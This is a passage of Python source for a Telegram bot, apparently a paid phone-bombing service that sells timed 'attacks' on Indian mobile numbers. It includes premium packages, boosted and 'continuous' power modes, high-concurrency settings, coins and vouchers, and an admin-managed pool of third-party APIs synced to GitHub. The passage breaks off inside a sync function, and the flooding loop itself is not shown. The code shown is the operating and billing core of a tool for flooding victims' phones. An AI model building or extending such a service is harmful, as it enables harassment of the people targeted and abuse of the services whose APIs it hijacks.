import asyncio
import aiohttp
import base64
import json
import logging
import os
import random
import sqlite3
import time
from datetime import datetime, timedelta
from io import BytesIO
from urllib.parse import urlparse
from dotenv import load_dotenv
from telegram import (
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    KeyboardButton,
)
from telegram.ext import (
    Application,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
    CallbackQueryHandler,
)

import hosting

load_dotenv()

# ==========================================
# ⚙️ CONFIGURATION & CREDENTIALS
# ==========================================
BOT_TOKEN = os.getenv("BOT_TOKEN")
ADMIN_ID = int(os.getenv("ADMIN_ID"))
DB_NAME = os.getenv("DB_NAME", "stallion_premium.db")
API_DATA_FILE = os.getenv("API_DATA_FILE", "apis_data.json")
API_GH_PATH_DEFAULT = os.getenv("API_GH_PATH", "apis_data.json")
MAX_CONCURRENT_REQUESTS = int(os.getenv("MAX_CONCURRENT_REQUESTS", "25"))
API_TIMEOUT = int(os.getenv("API_TIMEOUT", "3"))
CYCLE_SLEEP_NORMAL = float(os.getenv("CYCLE_SLEEP_NORMAL", "0.8"))
CYCLE_SLEEP_MAX = float(os.getenv("CYCLE_SLEEP_MAX", "0.02"))

NORMAL_DURATION = 2
PREMIUM_DURATION = 60
REFERRAL_REWARD_HOURS = 1
NORMAL_API_POWER_RATIO = 0.5

COIN_COST_PER_MINUTE = 5
DAILY_GIFT_COINS = 20

ADMIN_CONTACT = "@STALLIONAdminBot"

# ==========================================
# 🚀 API POOL (populated at runtime from JSON)
# ==========================================
ALL_APIS = []

# ==========================================
# 🎨 LOGGING
# ==========================================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ==========================================
# 📦 PREMIUM PACKAGES
# ==========================================
PREMIUM_PACKAGES = {
    "10":  {"days": 10,  "price": "₹50",  "name": "🔥 10 Days Storm"},
    "30":  {"days": 30,  "price": "₹150", "name": "⚡ 30 Days Nuclear"},
    "365": {"days": 365, "price": "₹500", "name": "☢️ 365 Days Atomic"},
}

# ==========================================
# ⚡ POWER MODES
# ==========================================
POWER_MODES = {
    "100": {"label": "⚡ 100% Standard", "mult": 1, "no_sleep": False, "vip_only": False, "owner_only": False},
    "200": {"label": "⚡⚡ 200% Boosted", "mult": 2, "no_sleep": False, "vip_only": True, "owner_only": False},
    "300": {"label": "⚡⚡⚡ 300% Overdrive", "mult": 3, "no_sleep": False, "vip_only": True, "owner_only": False},
    "max": {"label": "🔥 OWNER MAX (Continuous)", "mult": 3, "no_sleep": True, "vip_only": True, "owner_only": True},
}


def generate_voucher_code() -> str:
    return "".join(random.choices("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", k=10))


# ==========================================
# 💾 DATABASE MANAGER (main DB — users, settings, etc.)
# ==========================================
class Database:
    def __init__(self, db_path: str = DB_NAME):
        self.db_path = db_path
        self.conn = sqlite3.connect(db_path, check_same_thread=False)
        self.conn.row_factory = sqlite3.Row
        self.create_tables()

    def _commit_and_sync(self, reason: str, immediate: bool = False):
        self.conn.commit()
        sync_prefixes = (
            "grant_premium:", "revoke_premium:", "ban_status:", "protect_number:",
            "unprotect_number:", "add_channel:", "remove_channel:", "voucher_create:",
            "voucher_delete:", "voucher_redeem:", "coin_add:", "coin_deduct:",
            "daily_gift:", "setting:", "user_powers:",
        )
        if reason.startswith(sync_prefixes):
            try:
                hosting.mark_admin_change(reason)
            except Exception:
                pass

    def create_tables(self):
        c = self.conn.cursor()

        c.execute("""
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY,
                username TEXT,
                first_name TEXT,
                premium_expiry DATETIME,
                is_banned INTEGER DEFAULT 0,
                referred_by INTEGER,
                referral_count INTEGER DEFAULT 0,
                total_attacks INTEGER DEFAULT 0,
                daily_attacks INTEGER DEFAULT 0,
                daily_attack_date TEXT,
                coins INTEGER DEFAULT 0,
                last_daily_gift TEXT,
                allowed_powers TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        c.execute("""
            CREATE TABLE IF NOT EXISTS protected_numbers (
                phone TEXT PRIMARY KEY,
                added_by INTEGER,
                reason TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        c.execute("""
            CREATE TABLE IF NOT EXISTS force_channels (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                chat_id TEXT UNIQUE NOT NULL,
                title TEXT,
                invite_link TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        c.execute("""
            CREATE TABLE IF NOT EXISTS activity_logs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                action TEXT NOT NULL,
                details TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        c.execute("""
            CREATE TABLE IF NOT EXISTS vouchers (
                code TEXT PRIMARY KEY,
                coins INTEGER NOT NULL,
                uses_left INTEGER NOT NULL,
                expiry_date TEXT,
                created_by INTEGER,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        c.execute("""
            CREATE TABLE IF NOT EXISTS voucher_redemptions (
                voucher_code TEXT NOT NULL,
                user_id INTEGER NOT NULL,
                redeemed_at DATETIME DEFAULT CURRENT_TIMESTAMP,
                PRIMARY KEY (voucher_code, user_id)
            )
        """)
        c.execute("""
            CREATE TABLE IF NOT EXISTS settings (
                key TEXT PRIMARY KEY,
                value TEXT
            )
        """)
        # Legacy table — kept for one-time migration, no longer written to.
        c.execute("""
            CREATE TABLE IF NOT EXISTS api_pool (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT,
                url TEXT NOT NULL,
                method TEXT DEFAULT 'GET',
                headers TEXT,
                body TEXT,
                enabled INTEGER DEFAULT 1,
                last_status TEXT,
                last_latency INTEGER,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        self._ensure_columns()
        self.conn.commit()

    def _ensure_columns(self):
        c = self.conn.cursor()
        c.execute("PRAGMA table_info(users)")
        existing = {row["name"] for row in c.fetchall()}
        migrations = {
            "first_name": "TEXT",
            "is_banned": "INTEGER DEFAULT 0",
            "referred_by": "INTEGER",
            "referral_count": "INTEGER DEFAULT 0",
            "daily_attacks": "INTEGER DEFAULT 0",
            "daily_attack_date": "TEXT",
            "coins": "INTEGER DEFAULT 0",
            "last_daily_gift": "TEXT",
            "allowed_powers": "TEXT",
        }
        for col, col_type in migrations.items():
            if col not in existing:
                c.execute(f"ALTER TABLE users ADD COLUMN {col} {col_type}")

    # ---- Settings -----------------------------------------------------
    def get_setting(self, key: str, default=None):
        c = self.conn.cursor()
        c.execute("SELECT value FROM settings WHERE key = ?", (key,))
        row = c.fetchone()
        return row["value"] if row else default

    def set_setting(self, key: str, value: str):
        c = self.conn.cursor()
        c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)", (key, str(value)))
        self._commit_and_sync(f"setting:{key}", immediate=True)

    # ---- Activity Logs ------------------------------------------------
    def log_activity(self, user_id, action: str, details: str = "", immediate_sync: bool = False):
        c = self.conn.cursor()
        c.execute(
            "INSERT INTO activity_logs (user_id, action, details) VALUES (?, ?, ?)",
            (user_id, action, details),
        )
        self.conn.commit()
        if immediate_sync:
            try:
                hosting.mark_admin_change(f"log:{action}")
            except Exception:
                pass

    def get_recent_logs(self, limit: int = 20):
        c = self.conn.cursor()
        c.execute("SELECT * FROM activity_logs ORDER BY id DESC LIMIT ?", (limit,))
        return c.fetchall()

    # ---- Users --------------------------------------------------------
    def add_user(self, user_id, username, first_name="", referrer_id=None):
        c = self.conn.cursor()
        c.execute("SELECT user_id, referred_by FROM users WHERE user_id = ?", (user_id,))
        existing = c.fetchone()
        today_str = datetime.now().strftime("%Y-%m-%d")

        if existing is None:
            valid_referrer = None
            if referrer_id and referrer_id != user_id:
                c.execute("SELECT user_id FROM users WHERE user_id = ?", (referrer_id,))
                if c.fetchone():
                    valid_referrer = referrer_id
            c.execute(
                "INSERT INTO users (user_id, username, first_name, referred_by, daily_attacks, daily_attack_date, coins) "
                "VALUES (?, ?, ?, ?, 0, ?, 0)",
                (user_id, username, first_name or "", valid_referrer, today_str),
            )
            self._commit_and_sync(f"new_user:{user_id}", immediate=False)
            self.log_activity(user_id, "NEW_USER", f"@{username or 'none'} ({first_name or ''})")
            if valid_referrer:
                return self._process_referral(valid_referrer, user_id)
        else:
            c.execute("UPDATE users SET username = ?, first_name = ? WHERE user_id = ?",
                      (username, first_name or "", user_id))
            self.conn.commit()
        return None

    def _process_referral(self, referrer_id, referred_user_id):
        c = self.conn.cursor()
        c.execute("SELECT premium_expiry, referral_count FROM users WHERE user_id = ?", (referrer_id,))
        row = c.fetchone()
        if not row:
            return None
        now = datetime.now()
        current_expiry = self._parse_dt(row["premium_expiry"])
        base_time = current_expiry if (current_expiry and current_expiry > now) else now
        new_expiry = base_time + timedelta(hours=REFERRAL_REWARD_HOURS)
        new_ref_count = (row["referral_count"] or 0) + 1
        c.execute("UPDATE users SET premium_expiry = ?, referral_count = ? WHERE user_id = ?",
                  (new_expiry.isoformat(), new_ref_count, referrer_id))
        self._commit_and_sync(f"referral:{referrer_id}", immediate=True)
        self.log_activity(referrer_id, "REFERRAL_REWARD",
                          f"Referred {referred_user_id} (+{REFERRAL_REWARD_HOURS}h)")
        return {"referrer_id": referrer_id, "new_expiry": new_expiry, "referral_count": new_ref_count}

    def get_user(self, user_id):
        c = self.conn.cursor()
        c.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
        return c.fetchone()

    def get_all_user_ids(self):
        c = self.conn.cursor()
        c.execute("SELECT user_id FROM users WHERE is_banned = 0")
        return [row["user_id"] for row in c.fetchall()]

    def get_banned_users(self):
        c = self.conn.cursor()
        c.execute("SELECT * FROM users WHERE is_banned = 1 ORDER BY created_at DESC")
        return c.fetchall()

    def get_premium_users(self):
        c = self.conn.cursor()
        now_iso = datetime.now().isoformat()
        c.execute(
            "SELECT * FROM users WHERE premium_expiry IS NOT NULL AND premium_expiry > ? "
            "ORDER BY premium_expiry ASC",
            (now_iso,),
        )
        return c.fetchall()

    def get_stats(self):
        c = self.conn.cursor()
        total_users = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        banned_users = c.execute("SELECT COUNT(*) FROM users WHERE is_banned = 1").fetchone()[0]
        total_attacks = c.execute("SELECT COALESCE(SUM(total_attacks), 0) FROM users").fetchone()[0]
        protected_count = c.execute("SELECT COUNT(*) FROM protected_numbers").fetchone()[0]
        channels_count = c.execute("SELECT COUNT(*) FROM force_channels").fetchone()[0]
        total_coins = c.execute("SELECT COALESCE(SUM(coins), 0) FROM users").fetchone()[0]
        voucher_count = c.execute("SELECT COUNT(*) FROM vouchers").fetchone()[0]
        now_iso = datetime.now().isoformat()
        active_premium = c.execute(
            "SELECT COUNT(*) FROM users WHERE premium_expiry IS NOT NULL AND premium_expiry > ?",
            (now_iso,),
        ).fetchone()[0]
        # api_count comes from the new APIDatabase (JSON file)
        try:
            api_count = len(api_db.get_enabled())
        except Exception:
            api_count = 0
        return {
            "total_users": total_users, "active_premium": active_premium,
            "banned_users": banned_users, "total_attacks": total_attacks,
            "protected_count": protected_count, "channels_count": channels_count,
            "total_coins": total_coins, "voucher_count": voucher_count,
            "api_count": api_count,
        }

    @staticmethod
    def _parse_dt(val):
        if not val:
            return None
        if isinstance(val, datetime):
            return val
        try:
            return datetime.fromisoformat(str(val))
        except ValueError:
            return None

    def set_premium_days(self, user_id, days, extend=False):
        c = self.conn.cursor()
        c.execute("SELECT premium_expiry FROM users WHERE user_id = ?", (user_id,))
        row = c.fetchone()
        if not row:
            c.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
            current_expiry = None
        else:
            current_expiry = self._parse_dt(row["premium_expiry"])
        now = datetime.now()
        if extend and current_expiry and current_expiry > now:
            expiry = current_expiry + timedelta(days=days)
        else:
            expiry = now + timedelta(days=days)
        c.execute("UPDATE users SET premium_expiry = ? WHERE user_id = ?",
                  (expiry.isoformat(), user_id))
        self._commit_and_sync(f"grant_premium:{user_id}:{days}d", immediate=True)
        self.log_activity(user_id, "PREMIUM_GRANTED", f"{days}d -> {expiry.strftime('%Y-%m-%d %H:%M')}")
        return expiry

    def revoke_premium(self, user_id):
        c = self.conn.cursor()
        c.execute("UPDATE users SET premium_expiry = NULL WHERE user_id = ?", (user_id,))
        self._commit_and_sync(f"revoke_premium:{user_id}", immediate=True)
        self.log_activity(user_id, "PREMIUM_REVOKED", "Access removed by admin")

    def get_premium_expiry(self, user_id):
        row = self.get_user(user_id)
        if not row:
            return None
        exp = self._parse_dt(row["premium_expiry"])
        if exp and exp > datetime.now():
            return exp
        return None

    def is_premium(self, user_id) -> bool:
        return self.get_premium_expiry(user_id) is not None

    def set_ban_status(self, user_id, banned):
        c = self.conn.cursor()
        c.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        c.execute("UPDATE users SET is_banned = ? WHERE user_id = ?",
                  (1 if banned else 0, user_id))
        self._commit_and_sync(f"ban_status:{user_id}:{banned}", immediate=True)
        self.log_activity(user_id, "USER_BANNED" if banned else "USER_UNBANNED", f"status={banned}")

    def is_banned(self, user_id) -> bool:
        row = self.get_user(user_id)
        return bool(row and row["is_banned"] == 1)

    def set_user_powers(self, user_id, powers: list):
        c = self.conn.cursor()
        c.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        c.execute("UPDATE users SET allowed_powers = ? WHERE user_id = ?",
                  (json.dumps(powers), user_id))
        self._commit_and_sync(f"user_powers:{user_id}", immediate=True)
        self.log_activity(user_id, "POWERS_UPDATED", ",".join(powers))

    def get_user_powers(self, user_id) -> list:
        row = self.get_user(user_id)
        if not row:
            return ["100"]
        val = row["allowed_powers"] if "allowed_powers" in row.keys() else None
        if not val:
            return ["100"]
        try:
            return json.loads(val)
        except Exception:
            return ["100"]

    # ---- Coins --------------------------------------------------------
    def get_coins(self, user_id) -> int:
        row = self.get_user(user_id)
        return int(row["coins"] or 0) if row else 0

    def add_coins(self, user_id, amount, reason="coin_add") -> int:
        c = self.conn.cursor()
        c.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        c.execute("UPDATE users SET coins = COALESCE(coins, 0) + ? WHERE user_id = ?",
                  (amount, user_id))
        self._commit_and_sync(f"{reason}:{user_id}:{amount}", immediate=True)
        self.log_activity(user_id, "COINS_ADDED", f"+{amount} ({reason})")
        return self.get_coins(user_id)

    def deduct_coins(self, user_id, amount) -> bool:
        c = self.conn.cursor()
        c.execute("SELECT coins FROM users WHERE user_id = ?", (user_id,))
        row = c.fetchone()
        if not row or int(row["coins"] or 0) < amount:
            return False
        c.execute("UPDATE users SET coins = coins - ? WHERE user_id = ? AND coins >= ?",
                  (amount, user_id, amount))
        if c.rowcount == 0:
            self.conn.rollback()
            return False
        self._commit_and_sync(f"coin_deduct:{user_id}:{amount}", immediate=True)
        self.log_activity(user_id, "COINS_DEDUCTED", f"-{amount}")
        return True

    # ---- Daily Gift ---------------------------------------------------
    def can_claim_daily_gift(self, user_id) -> bool:
        row = self.get_user(user_id)
        if not row:
            return True
        return row["last_daily_gift"] != datetime.now().strftime("%Y-%m-%d")

    def claim_daily_gift(self, user_id, amount=DAILY_GIFT_COINS) -> int:
        c = self.conn.cursor()
        today = datetime.now().strftime("%Y-%m-%d")
        c.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (user_id,))
        c.execute("UPDATE users SET coins = COALESCE(coins, 0) + ?, last_daily_gift = ? WHERE user_id = ?",
                  (amount, today, user_id))
        self._commit_and_sync(f"daily_gift:{user_id}:{amount}", immediate=True)
        self.log_activity(user_id, "DAILY_GIFT", f"+{amount}")
        return self.get_coins(user_id)

    # ---- Vouchers -----------------------------------------------------
    def create_voucher(self, coins, uses, expiry_date, admin_id):
        c = self.conn.cursor()
        for _ in range(10):
            code = generate_voucher_code()
            try:
                c.execute(
                    "INSERT INTO vouchers (code, coins, uses_left, expiry_date, created_by) "
                    "VALUES (?, ?, ?, ?, ?)",
                    (code, coins, uses, expiry_date, admin_id),
                )
                self._commit_and_sync(f"voucher_create:{code}:{coins}:{uses}", immediate=True)
                self.log_activity(admin_id, "VOUCHER_CREATED", f"code={code} coins={coins} uses={uses}")
                return code
            except sqlite3.IntegrityError:
                continue
        return None

    def get_voucher(self, code):
        code = code.strip().upper()
        c = self.conn.cursor()
        c.execute("SELECT * FROM vouchers WHERE code = ?", (code,))
        return c.fetchone()

    def redeem_voucher(self, code, user_id):
        code = code.strip().upper()
        c = self.conn.cursor()
        c.execute("SELECT * FROM vouchers WHERE code = ?", (code,))
        v = c.fetchone()
        if not v:
            return {"error": "not_found"}
        if v["expiry_date"]:
            try:
                if datetime.fromisoformat(v["expiry_date"]) < datetime.now():
                    return {"error": "expired"}
            except ValueError:
                pass
        if int(v["uses_left"] or 0) <= 0:
            return {"error": "used_up"}
        c.execute("SELECT 1 FROM voucher_redemptions WHERE voucher_code = ? AND user_id = ?",
                  (code, user_id))
        if c.fetchone():
            return {"error": "already_redeemed"}
        c.execute("UPDATE vouchers SET uses_left = uses_left - 1 WHERE code = ? AND uses_left > 0",
                  (code,))
        if c.rowcount == 0:
            self.conn.rollback()
            return {"error": "used_up"}
        c.execute("INSERT INTO voucher_redemptions (voucher_code, user_id) VALUES (?, ?)",
                  (code, user_id))
        c.execute("UPDATE users SET coins = COALESCE(coins, 0) + ? WHERE user_id = ?",
                  (v["coins"], user_id))
        self._commit_and_sync(f"voucher_redeem:{code}:{user_id}:{v['coins']}", immediate=True)
        self.log_activity(user_id, "VOUCHER_REDEEMED", f"{code} +{v['coins']}")
        return {"success": True, "coins": int(v["coins"])}

    def delete_voucher(self, code):
        code = code.strip().upper()
        c = self.conn.cursor()
        c.execute("DELETE FROM vouchers WHERE code = ?", (code,))
        deleted = c.rowcount > 0
        if deleted:
            self._commit_and_sync(f"voucher_delete:{code}", immediate=True)
            self.log_activity(ADMIN_ID, "VOUCHER_DELETED", code)
        else:
            self.conn.commit()
        return deleted

    def list_vouchers(self):
        c = self.conn.cursor()
        c.execute("SELECT * FROM vouchers ORDER BY created_at DESC")
        return c.fetchall()

    # ---- Protected numbers -------------------------------------------
    def protect_number(self, phone, admin_id, reason="Protected by Admin"):
        c = self.conn.cursor()
        c.execute("INSERT OR REPLACE INTO protected_numbers (phone, added_by, reason) VALUES (?, ?, ?)",
                  (phone, admin_id, reason))
        self._commit_and_sync(f"protect_number:{phone}", immediate=True)
        self.log_activity(admin_id, "NUMBER_PROTECTED", f"+91 {phone} ({reason})")

    def unprotect_number(self, phone, admin_id):
        c = self.conn.cursor()
        c.execute("DELETE FROM protected_numbers WHERE phone = ?", (phone,))
        deleted = c.rowcount > 0
        if deleted:
            self._commit_and_sync(f"unprotect_number:{phone}", immediate=True)
            self.log_activity(admin_id, "NUMBER_UNPROTECTED", f"+91 {phone}")
        else:
            self.conn.commit()
        return deleted

    def is_number_protected(self, phone) -> bool:
        c = self.conn.cursor()
        c.execute("SELECT 1 FROM protected_numbers WHERE phone = ?", (phone,))
        return c.fetchone() is not None

    def get_protected_numbers(self):
        c = self.conn.cursor()
        c.execute("SELECT * FROM protected_numbers ORDER BY created_at DESC")
        return c.fetchall()

    # ---- Force channels ----------------------------------------------
    def add_force_channel(self, chat_id, title="", invite_link=""):
        c = self.conn.cursor()
        c.execute("INSERT OR REPLACE INTO force_channels (chat_id, title, invite_link) VALUES (?, ?, ?)",
                  (str(chat_id).strip(), title.strip(), invite_link.strip()))
        self._commit_and_sync(f"add_channel:{chat_id}", immediate=True)
        self.log_activity(ADMIN_ID, "FORCE_CHANNEL_ADD", f"{chat_id} ({title})")

    def remove_force_channel(self, chat_id):
        c = self.conn.cursor()
        c.execute("DELETE FROM force_channels WHERE chat_id = ?", (str(chat_id).strip(),))
        deleted = c.rowcount > 0
        if deleted:
            self._commit_and_sync(f"remove_channel:{chat_id}", immediate=True)
            self.log_activity(ADMIN_ID, "FORCE_CHANNEL_REMOVE", str(chat_id))
        else:
            self.conn.commit()
        return deleted

    def get_force_channels(self):
        c = self.conn.cursor()
        c.execute("SELECT * FROM force_channels ORDER BY id ASC")
        return c.fetchall()

    def record_attack_start(self, user_id, phone, duration, mode_label):
        today_str = datetime.now().strftime("%Y-%m-%d")
        c = self.conn.cursor()
        c.execute(
            "UPDATE users SET total_attacks = COALESCE(total_attacks, 0) + 1, "
            "daily_attacks = COALESCE(daily_attacks, 0) + 1, daily_attack_date = ? "
            "WHERE user_id = ?",
            (today_str, user_id),
        )
        self._commit_and_sync(f"attack_start:{user_id}", immediate=False)
        self.log_activity(user_id, "ATTACK_STARTED", f"+91 {phone} | {duration}m | {mode_label}")

    # ---- Legacy api_pool readers (used only for one-time migration) ---
    def get_all_apis_legacy(self):
        c = self.conn.cursor()
        c.execute("SELECT * FROM api_pool ORDER BY id ASC")
        return c.fetchall()

    # ---- Well-formatted DB text dump ---------------------------------
    def dump_db_as_text(self) -> str:
        lines = []
        bar = "=" * 80
        lines.append(bar)
        lines.append("STALLION PREMIUM DATABASE SNAPSHOT")
        lines.append(bar)
        lines.append(f"Generated:   {datetime.now().isoformat()}")
        lines.append(f"DB File:     {self.db_path}")
        lines.append("")

        tables = [
            "users",
            "protected_numbers",
            "force_channels",
            "vouchers",
            "voucher_redemptions",
            "settings",
            "activity_logs",
        ]
        c = self.conn.cursor()

        for table in tables:
            lines.append(bar)
            lines.append(f"TABLE: {table}")
            lines.append(bar)
            try:
                c.execute(f"SELECT * FROM {table}")
                columns = [d[0] for d in c.description]
                rows = c.fetchall()
                lines.append(f"Columns ({len(columns)}): {', '.join(columns)}")
                lines.append(f"Rows: {len(rows)}")
                lines.append("-" * 80)
                if not rows:
                    lines.append("(empty table)")
                    lines.append("")
                    continue
                for idx, row in enumerate(rows, 1):
                    lines.append(f"Row #{idx}")
                    for col, val in zip(columns, row):
                        if val is None:
                            val_str = "(null)"
                        elif isinstance(val, bytes):
                            val_str = f"<binary {len(val)} bytes>"
                        else:
                            val_str = str(val)
                        if "\n" in val_str:
                            val_str = val_str.replace("\n", "\\n")
                        lines.append(f"    {col}: {val_str}")
                    lines.append("")
            except Exception as e:
                lines.append(f"[ERROR reading {table}: {e}]")
                lines.append("")
        return "\n".join(lines)


# ==========================================
# 🔌 API DATABASE (separate JSON file: apis_data.json)
# ==========================================
class APIDatabase:
    """APIs stored in their own JSON file, synced separately to the DB repo."""

    def __init__(self, path: str = API_DATA_FILE):
        self.path = path
        self.apis = []
        self.load()

    def load(self):
        if os.path.exists(self.path):
            try:
                with open(self.path, "r", encoding="utf-8") as f:
                    data = json.load(f)
                if isinstance(data, dict):
                    self.apis = data.get("apis", [])
                elif isinstance(data, list):
                    self.apis = data
                else:
                    self.apis = []
                logger.info(f"Loaded {len(self.apis)} APIs from {self.path}")
            except Exception as e:
                logger.error(f"Failed to load API JSON: {e}")
                self.apis = []
        else:
            self.apis = []

    def save(self) -> bool:
        try:
            folder = os.path.dirname(self.path)
            if folder:
                os.makedirs(folder, exist_ok=True)
            with open(self.path, "w", encoding="utf-8") as f:
                json.dump({
                    "apis": self.apis,
                    "updated_at": datetime.now().isoformat(),
                    "total": len(self.apis),
                    "enabled": len([a for a in self.apis if a.get("enabled", True)]),
                }, f, indent=2, ensure_ascii=False)
            return True
        except Exception as e:
            logger.error(f"Failed to save API JSON: {e}")
            return False

    def _next_id(self) -> int:
        if not self.apis:
            return 1
        return max((int(a.get("id", 0)) for a in self.apis), default=0) + 1

    def add(self, name, url, method="GET", headers=None, body=None) -> int:
        api_id = self._next_id()
        api = {
            "id": api_id,
            "name": name or f"API-{api_id}",
            "url": url,
            "method": (method or "GET").upper(),
            "headers": headers,
            "body": body,
            "enabled": True,
            "last_status": None,
            "last_latency": None,
            "created_at": datetime.now().isoformat(),
        }
        self.apis.append(api)
        self.save()
        self._trigger_sync(f"api_file:add:{api_id}")
        return api_id

    def delete(self, api_id) -> bool:
        before = len(self.apis)
        self.apis = [a for a in self.apis if int(a.get("id", -1)) != int(api_id)]
        if len(self.apis) < before:
            self.save()
            self._trigger_sync(f"api_file:del:{api_id}")
            return True
        return False

    def get(self, api_id):
        for a in self.apis:
            if int(a.get("id", -1)) == int(api_id):
                return a
        return None

    def get_all(self):
        return list(self.apis)

    def get_enabled(self):
        return [a for a in self.apis if a.get("enabled", True)]

    def update_status(self, api_id, enabled=None, status=None, latency=None, save=True) -> bool:
        for a in self.apis:
            if int(a.get("id", -1)) == int(api_id):
                if enabled is not None:
                    a["enabled"] = bool(enabled)
                if status is not None:
                    a["last_status"] = str(status)
                if latency is not None:
                    a["last_latency"] = int(latency)
                if save:
                    self.save()
                return True
        return False

    def clear(self):
        self.apis = []
        self.save()
        self._trigger_sync("api_file:clear")

    def get_stats(self) -> dict:
        return {
            "total": len(self.apis),
            "enabled": len(self.get_enabled()),
        }

    def _trigger_sync(self, reason: str):
        try:
            loop = asyncio.get_running_loop()
            loop.create_task(_sync_api_file_to_github())
        except RuntimeError:
            logger.debug(f"API sync deferred (no running loop): {reason}")

    def dump_as_text(self) -> str:
        bar = "=" * 80
        lines = [bar, "STALLION API DATABASE SNAPSHOT", bar]
        lines.append(f"Generated:     {datetime.now().isoformat()}")
        lines.append(f"JSON File:     {self.path}")
        lines.append(f"Total APIs:    {len(self.apis)}")
        lines.append(f"Enabled APIs:  {len(self.get_enabled())}")
        lines.append("")
        if not self.apis:
            lines.append("(no APIs configured)")
            return "\n".join(lines)
        for i, api in enumerate(self.apis, 1):
            lines.append("-" * 80)
            lines.append(f"API #{i} — {api.get('name', 'unnamed')}")
            lines.append("-" * 80)
            lines.append(f"    ID:            {api.get('id')}")
            lines.append(f"    Name:          {api.get('name')}")
            lines.append(f"    URL:           {api.get('url')}")
            lines.append(f"    Method:        {api.get('method', 'GET')}")
            lines.append(f"    Enabled:       {api.get('enabled', True)}")
            if api.get("headers") is not None:
                lines.append(f"    Headers:       {json.dumps(api['headers'], ensure_ascii=False)}")
            if api.get("body") is not None:
                lines.append(f"    Body:          {json.dumps(api['body'], ensure_ascii=False)}")
            lines.append(f"    Last Status:   {api.get('last_status')}")
            lines.append(f"    Last Latency:  {api.get('last_latency')}")
            lines.append(f"    Created:       {api.get('created_at')}")
            lines.append("")
        return "\n".join(lines)


# ==========================================
# ☁️ GITHUB SYNC HELPERS FOR apis_data.json
# ==========================================
def _get_gh_token():
    for attr in ("GH_TOKEN", "GITHUB_TOKEN", "TOKEN", "_token", "_gh_token", "_GH_TOKEN"):
        v = getattr(hosting, attr, None)
        if isinstance(v, str) and v:
            return v
    for var in ("GH_TOKEN", "GITHUB_TOKEN", "GITHUB_PAT"):
        v = os.getenv(var)
        if v:
            return v
    return None


def _get_gh_repo():
    v = getattr(hosting, "GH_REPO", None)
    if v:
        return v
    return os.getenv("GH_REPO") or os.getenv("GITHUB_REPO") or ""


def _get_gh_branch():
    v = getattr(hosting, "GH_BRANCH", None)
    if v:
        return v
    return os.getenv("GH_BRANCH") or os.getenv("GITHUB_BRANCH") or "main"


def _get_api_gh_path():
    if os.getenv("API_GH_PATH"):
        return os.getenv("API_GH_PATH")
    # Try to place next to the main DB in the repo, else at root
    try:
        main_path = hosting._resolve_gh_path()
        if main_path and "/" in main_path:
            folder = main_path.rsplit("/", 1)[0]
            return f"{folder}/{API_GH_PATH_DEFAULT}"
    except Exception:
        pass
    return API_GH_PATH_DEFAULT


async def _sync_api_file_to_github() -> bool:
    token = _get_gh_token()
    repo = _get_gh_repo()
    branch = _get_gh_branch()
    gh_path = _get_api_gh_path()

    if not token or not repo:
        logger.debug("API file sync skipped (no GitHub credentials)")
        return False

    if not os.path.exists(API_DATA_FILE):
        logger.debug("API JSON file not on disk yet, skipping sync")
        return False

    try:
        with open(API_DATA_FILE, "rb") as f:
            content = f.read()
    except Exception as e:
        logger.error(f"Read API JSON failed: {e}")
        return False

    content_b64 = base64.b64encode(content).decode("ascii")
    url = f"https://api.github.com/repos/{repo}/contents/{gh_path}"
    headers = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/vnd.github+json",
        "X-GitHub-Api-Version": "2022-11-28",
    }

    try:
        async with aiohttp.ClientSession() as session:
            sha = None
            async with session.get(url, headers=headers, params={"ref": branch}) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    sha = data.get("sha")

            payload = {
                "message": f"chore(api-data): sync {gh_path} — {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
                "content": content_b64,
                "branch": branch,
            }
            if sha:
                payload["sha"] = sha

            async with session.put(url, headers=headers, json=payload) as resp:
                if resp.status in (200, 201):
                    logger.info(f"✅ API file synced to GitHub: {repo}/{gh_path}")
                    return True
                body = await resp.text()
                logger.warning(f"GitHub API file push failed: {resp.status} — {body[:200]}")
                return False
    except Exception as e:
        logger.error(f"GitHub API file sync error: {e}")
        return False


async def _pull_api_file_from_github() -> bool:
    token = _get_gh_token()
    repo = _get_gh_repo()
    branch = _get_gh_branch()
    gh_path = _get_api_gh_path()

    if not token or not repo:
        logger.info("GitHub API file pull skipped (no credentials)")
        return False

    url = f"https://api.github.com/repos/{repo}/contents/{gh_path}"
    headers = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/vnd.github+json",
    }

    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(url, headers=headers, params={"ref": branch}) as resp:
                if resp.status == 404:
                    logger.info(f"No remote API file at {gh_path} yet (this is normal on first run)")
                    return False
                if resp.status != 200:
                    logger.warning(f"GitHub API file pull returned {resp.status}")
                    return False
                data = await resp.json()
                content_b64 = data.get("content", "")
                if not content_b64:
                    return False
                content = base64.b64decode(content_b64)

